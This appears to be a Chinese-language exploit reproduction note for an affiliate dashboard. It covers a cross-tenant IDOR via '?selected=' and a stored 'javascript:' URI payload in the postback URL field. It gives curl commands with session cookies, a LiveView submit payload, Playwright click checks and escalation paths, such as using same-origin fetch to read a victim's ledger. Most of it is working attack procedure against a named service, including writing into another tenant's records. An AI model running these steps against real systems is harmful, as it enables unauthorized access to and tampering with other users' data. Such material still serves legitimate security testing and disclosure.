# affiliates.partners.io：postback[url] 协议未白名单 → javascript: URI 持久化 + 跨租户渲染

## 一句话结论
`/affiliate/dashboard/postbacks` 的 `postback[url]` 只校验“能解析为 URL”，不限制 scheme；`javascript:` URI 会被接受并落库，SSR 原样写进 `<a href="..." target="_blank">` 与可见文本。当前模板的 `target="_blank"` 让 Chromium 阻断 `javascript:` 导航，所以是**存储型客户端注入（输出编码/协议白名单缺失），不是可用 XSS**。

## 前置条件
- 一个已审批的联盟/代理账号 A（能进 Postbacks 页）。
- 第二个自控账号 B，用于证明“跨租户渲染”。
- 真实浏览器（Phoenix LiveView，保存走 WebSocket；纯 HTTP POST 表单不生效）。
- curl 一律 `--noproxy '*'` 直连（代理会 TLS EOF / 污染结论）。

## 1. 基线：确认表单与会话
```bash
curl -sS --noproxy '*' -b 'affiliate_session_v4=<A 的 JWT>' \
  'https://affiliates.partners.io/affiliate/dashboard/postbacks' -o A_pb.html
# 期望：200，表格里有 postback 行；抽屉由 ?selected=<id> 按主键加载
```

## 2. 跨租户定位（依赖同页 ?selected= 未校验归属）
```bash
curl -sS --noproxy '*' -b 'affiliate_session_v4=<A 的 JWT>' \
  'https://affiliates.partners.io/affiliate/dashboard/postbacks?selected=<B 的 postback id>' \
  -o A_sel.html
```
判据：表格仍只列 A 自己的行，但抽屉里
```html
<input name="postback[url]" value="https://...?m=<B 的唯一 marker>">
```
预填了他人的 URL —— 说明记录按全局主键取，未加当前联盟作用域。

## 3. 提交 javascript: URI（LiveView 表单）
用 Playwright/Chromium 带 A 的 cookie 打开步骤 2 的 URL，等 LiveView 连上（页面出现 `phx-` 属性），把抽屉里的 `postback[url]` 改为：
```
javascript://affiliates.partners.io/%0Aalert(document.domain)
```
点击保存。等价事件负载：
```
event: form
type: submit
value: postback%5Burl%5D=javascript%3A%2F%2Faffiliates.partners.io%2F%250Aalert(document.domain)&postback%5Bstatus%5D=true
```
判据：
- 回包 `{"status":"ok","response":{}}`（phx_reply ok）；
- **没有** “must be a valid URL” 之类的校验错误。

> `javascript://host/%0Acode` 是常用形态：`//host/` 作为注释吞掉，换行后的 `<code>` 才被执行。
> 使用自己的域名/任意 host 均可，host 部分不参与执行。

## 4. 回读：原样进 href（A 与 B 各自回读）
```bash
curl -sS --noproxy '*' -b 'affiliate_session_v4=<A 的 JWT>' \
  'https://affiliates.partners.io/affiliate/dashboard/postbacks' -o A_pb_now.html
curl -sS --noproxy '*' -b 'affiliate_session_v4=<B 的 JWT>' \
  'https://affiliates.partners.io/affiliate/dashboard/postbacks' -o B_pb_now.html
grep -n 'href="javascript:' A_pb_now.html B_pb_now.html
```
实测回显：
```html
<a ... data-phx-link="redirect" data-phx-link-state="push"
   href="javascript://affiliates.partners.io/%0Aalert(document.domain)"
   target="_blank">javascript://affiliates.partners.io/%0Aalert(document.domain)</a>
```
- A 原本保存的 `https://.../x` 被替换；
- B 自己的页面（独立会话、独立加载）row0 出现同一 href；
- HEEx 只转义 `& < > "`（文本与 href 中的 `&` 均显示为 `&amp;`），**不做协议过滤** —— 所以这是“协议白名单缺失”，不是 HTML 标签注入。

## 5. 执行性判定（必做，别只看 href）
真实 Chrome / Playwright 左键点击该链接，同时观察：
- `page.on('dialog')` 是否触发；
- 点击事件 `defaultPrevented` 是否 false（LiveView 未拦截）；
- 点击后新开的 page URL。

实测（LiveView 已连接、`isTrusted=true`）：
```json
{"dialogs": [], "pages_after": ["postbacks?selected=82767", "about:blank"],
 "clicks": [{"href": "javascript://...", "prevented": false, "trusted": true}]}
```
→ 新开 `about:blank`，`javascript:` 被 Chromium 在 `target=_blank` 新标签中阻断，无脚本执行。会话 cookie `affiliate_session_v4` 为 HttpOnly，也无法直接读。

对照实验：同一载荷放在**无 target** 的 anchor / 赋给 `location.href`，本地 Chrome 正常执行 —— 证明限制来自模板的 `target="_blank"`，不是载荷写法问题。

## 影响与升级路径
- 现状：存储型客户端注入 + 跨租户持久化（A 写 B 的记录），低危。
- 可升级条件（任一）：
  1. 模板去掉 `target="_blank"`，改为同页 `data-phx-link` 跳转 / 直接赋 `location.href`；
  2. 浏览器允许 `javascript:` 在新标签页执行；
  3. 存在其它渲染点（导出、邮件模板、第三方面板）不复用 `target`。
- 一旦执行成功：脚本位于 `affiliates.partners.io` 同源，可 `fetch('/affiliate/statement')` 等私有接口，以受害者身份读取联盟账本/推广数据；该站 JWT 有效期极长且注销不吊销（见相关条目 `affiliates-partners-logout-jwt-not-revoked`）。

## 判据清单
1. 表单接受非 `http(s)` scheme 且回 `phx_reply ok`；
2. A 写入后 **B 用自己的会话**页面渲染出同一 href（跨租户持久化）；
3. 真实可信点击是否真的执行脚本。
只有第 3 条成立才能按 XSS / 会话接管报。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| curl POST 无 phx_reply | LiveView 只认 WebSocket 事件，必须真实浏览器 |
| 302 / 登录页 | `affiliate_session_v4` 缺失或已失效 |
| 表单报 “must be a valid URL” | 目标已加 scheme 白名单（即已修复）→ 放弃 |
| 抽屉为空 | `selected` 指向不存在的 id |
| href 有载荷但点击无反应 | `target="_blank"` 下浏览器阻断 javascript:，属预期限制 |
| 点击后页面没变但没弹窗 | 看 `defaultPrevented`；若 true 则前端已拦截该链接 |

## 相关条目
- `affiliates-partners-postbacks-selected-cross-tenant-idor-rw`：同页 `?selected=` 跨租户读写的完整复现（本条的前置）。注意：那条里“url 必须 http(s)”只是猜测，**本条实测证明不校验 scheme**。
- `affiliate-postback-server-side-delivery-hijack-proof`：postback 后端真实投递与回调劫持。
- `affiliates-partners-logout-jwt-not-revoked`：JWT 注销不吊销，放大任何已实现脚本执行的影响。